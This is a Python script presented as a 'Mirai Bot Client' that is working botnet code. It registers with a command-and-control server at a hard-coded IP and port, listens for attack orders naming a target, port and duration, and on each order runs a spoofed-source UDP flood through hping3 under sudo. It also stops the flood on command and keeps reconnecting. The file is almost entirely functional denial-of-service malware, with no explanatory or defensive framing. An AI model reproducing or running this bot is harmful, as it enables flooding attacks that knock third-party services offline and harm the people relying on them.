
#!/usr/bin/env python3
"""
Mirai Bot Client - Connects to C2 Server and executes attack commands
"""

import socket
import subprocess
import time
import threading

C2_IP = "192.168.0.161"
C2_PORT = 101

attack_process = None
attack_running = False

def connect_to_c2():
    global attack_process, attack_running
    
    while True:
        try:
            print(f"[*] Connecting to C2 server at {C2_IP}:{C2_PORT}...")
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((C2_IP, C2_PORT))
            
            s.send(b"bot_register")
            
            print(f"[+] Connected and registered as bot.")
            
            while True:
                data = s.recv(1024)
                if not data:
                    break
                
                command = data.decode().strip()
                print(f"[*] Command received: {command}")
                
                if command.startswith("ATTACK:"):
                    # Parse attack command: ATTACK:IP:PORT:DURATION
                    parts = command.split(":")
                    if len(parts) == 4:
                        _, target, port, duration = parts
                        print(f"[!] ATTACK ORDER: {target}:{port} for {duration}s")
                        
                        # Stop any existing attack
                        if attack_process:
                            attack_process.terminate()
                        
                        # Launch new attack
                        attack_cmd = [
                            "sudo", "hping3", "--udp", "--flood",
                            "--rand-source", target, "-p", port
                        ]
                        attack_process = subprocess.Popen(attack_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                        attack_running = True
                        
                        # Wait for attack duration
                        time.sleep(int(duration))
                        
                        # Stop attack
                        if attack_process:
                            attack_process.terminate()
                            attack_process = None
                        attack_running = False
                        print(f"[!] Attack finished")
                
                elif command == "STOP":
                    print(f"[!] Stop command received")
                    if attack_process:
                        attack_process.terminate()
                        attack_process = None
                    attack_running = False
                    
        except Exception as e:
            print(f"[-] Error: {e}. Reconnecting in 10 seconds...")
            time.sleep(10)

if __name__ == "__main__":
    connect_to_c2()
                   
